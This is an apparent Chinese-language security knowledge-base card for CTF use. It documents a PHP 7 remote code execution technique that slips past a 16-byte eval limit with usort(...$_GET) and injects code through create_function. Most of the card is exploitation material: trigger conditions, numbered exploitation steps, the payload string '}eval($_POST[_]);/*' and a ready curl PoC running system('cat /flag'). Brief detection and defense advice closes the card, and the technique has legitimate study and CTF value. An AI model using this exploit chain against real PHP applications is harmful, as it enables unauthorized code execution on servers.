---
id: web-php-rce-eval-usort-spread-create-function-injection
title: 17 字符 eval 限制下 usort(...$_GET) 展开：create_function 代码位注入执行任意 PHP
type: scenario
domain: web
path: web/php/rce
technique: php-eval-usort-spread-create-function-injection
tags:
- php
- rce
- eval
- usort
- create-function
- spread
- length-limit
- callback-injection
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-20'
updated: '2026-11-20'
verification:
  verified_by: verifier-V981
  verified_at: '2026-11-20T23:34:21+08:00'
  notes: 已对照原文核对：usort(...$_GET) 展开加 create_function 代码位注入链与原文一致；本地 PHP 7.3.4 无害复测确认两元素回调收到(元素0,元素1)、注入串位于第二元素才落入 $code 在定义期执行（第一元素报 unexpected } 解析错误），worker 调整顺序及与原文差异说明成立；PHP 8 无 create_function；未对真实目标验证。
url: /docs/web/php/rce/web-php-rce-eval-usort-spread-create-function-injection/
draft: false
kb_aliases:
- usort(...$_GET)
- create_function 代码位注入
- '}eval($_POST[_]);/*'
- 展开运算符绕过长度限制
- PHP7 create_function 回调注入
- usort spread RCE
---

## 一句话结论

当 `eval($param)` 的长度上限只有 16 字节且只屏蔽 eval/assert 关键字时，`usort(...$_GET)`（15 字节）可以把整个 `$_GET` 的取值顺序展开成 usort 的「待排序数组 + 比较回调」两个实参；把回调设为 `create_function`，并让被比较数组的第二个元素为 `}eval($_POST[_]);/*`，create_function 拼装 lambda 时该串会闭合函数体、在定义阶段执行任意 PHP，命令代码从 POST 参数 `_` 传入。

## 原理

- **spread 把 superglobal 变成实参**：`...` 展开运算符按数组顺序把值作为位置实参传入。请求 `?1[]=A&1[]=B&2=create_function` 使 `$_GET` 为 `[1 => ['A','B'], 2 => 'create_function']`，`usort(...$_GET)` 等价于 `usort(['A','B'], 'create_function')`，外层 payload 只有 15 字节。
- **usort 的比较回调**：usort 在用自定义回调排序时，会把被比较的两个元素按数组顺序作为两个实参调用回调。PHP 7.3.4 本地验证：两元素数组的比较回调收到 `(元素0, 元素1)`。
- **create_function 的拼装机制**：`create_function($args, $code)` 内部 eval 形如 `function __lambda_func($args) { $code }` 的代码。`$args` 落在参数表、`$code` 落在函数体；若 `$code` 以 `}` 开头，则函数体被提前闭合，其后的 `eval(...);` 在**函数定义时**执行，末尾 `/*` 把自动补上的收尾 `}` 注释掉。
- **注入串必须落在 $code**：因此 `}eval($_POST[_]);/*` 必须是数组里的**第二个**元素（比较回调的第二个实参）。若把它放在第一个元素，create_function 会把它当作参数表 `$args`，得到 `syntax error, unexpected '}'`（已在 PHP 7.3.4 用无害 echo 载荷验证两种顺序：只有第二元素位置成立）。
- **`$_POST[_]` 的常量退化**：PHP 7 中未定义常量 `_` 被当作字符串 `"_"`（伴随 warning），所以代码取自 `$_POST['_']`；PHP 8 对该写法抛 Error，但 create_function 在 PHP 8 已被移除，本链限定 PHP 7。
- **为什么能过限制**：15 字节 payload 不含 `eval`/`assert` 子串；注入串、函数名和命令全部藏在其它 GET/POST 参数里，不参与长度检查。

## 触发条件

- `eval($param)`，前置校验限制 `strlen($param) < 17`（或类似 ≤16 字节）且只按关键词屏蔽 `eval`/`assert`。
- PHP 7.x（create_function 在 PHP 8.0 移除；7.2+ 有弃用警告，若被自定义错误处理器转成异常则失败）。
- `param` 不能与被展开的 superglobal 同源：若 `param` 放在 `$_GET` 中，`...$_GET` 会把它自身也展开成第 3 个实参导致 `usort()` 参数数量错误；应把 `param=usort(...$_GET)` 放在 POST（`$_REQUEST`/`$_POST` 读取时），让 `$_GET` 里只剩下 `1`、`2`。
- `usort`、`create_function` 未被 `disable_functions` 禁用，`eval` 可用。

## 利用步骤

1. 确认 eval 入口来自 `$_REQUEST`/`$_POST`，并满足长度与关键字限制。
2. POST 提交 `param=usort(...$_GET)`。
3. GET 提交被展开的两实参：`1[]=`（第一个元素留空）、`1[]=}eval($_POST[_]);/*`（第二个元素，即 `$code`）、`2=create_function`。
4. POST 再提交 `_=system('cat /flag');`（或 `phpinfo();`）作为被 eval 的代码；create_function 定义时执行，结果直接出现在响应中。
5. 若比较回调参数顺序在该版本/实现下相反，交换两个 `1[]` 元素的位置重试。

## PoC

```bash
curl -s 'http://target/?1[]=&1[]=%7Deval(%24_POST%5B_%5D)%3B%2F*&2=create_function' \
  --data-urlencode 'param=usort(...$_GET)' \
  --data-urlencode "_=system('cat /flag');"
```

- `%7Deval(%24_POST%5B_%5D)%3B%2F*` 解码为 `}eval($_POST[_]);/*`，位于数组第二个元素。
- `param` 走 POST，避免混入被展开的 `$_GET`。
- `create_function('', '}eval($_POST[_]);/*')` 在定义阶段执行 `eval($_POST['_'])`。

## 变体与关联

- **换 superglobal**：`usort(...$_REQUEST)`、`usort(...$_POST)` 同理，只需把外层 `param` 放到未被展开的通道。
- **同 sink 其它注入形态**：create_function 还可从参数表注入（`$args` 写 `){...}`）或在代码位注入后立即调用 `create_function('', 'phpinfo()')()`；反序列化触发点的 `}`+八进制转义变体见 [[web-php-rce-create-function-callback-gadget]]。本卡差异在于触发链是「eval 长度限制 + spread 展开 + 比较回调」。
- **与长度限制 trampoline 卡的区别**：[[web-php-rce-eval-length-limit-superglobal-trampoline]] 把命令/文件外置到普通参数；本卡把请求参数展开成“数组+回调”的函数调用，利用 create_function 自身的代码拼装缺陷。
- **边界**：PHP 8 无 create_function；若 eval 前过滤 `_`、`}`、`/*` 或 `create_function` 关键词则失效；警告被转异常、或 `usort` 回调返回值比较导致异常时可能中断。

## 检测与防御

- 禁止 `eval` 处理请求数据；长度限制不能作为防护。
- WAF/代码审计关注：`usort`/`uasort`/`call_user_func` 等回调形参函数配合 `...$_GET`/`...$_REQUEST` 展开、`create_function` 作为回调、payload 中的 `}.../*` 闭合注释特征。
- 升级到 PHP 8+（create_function 已移除）并移除 `create_function` 调用点；对 `param` 长度校验之外，增加内容白名单而非黑名单。
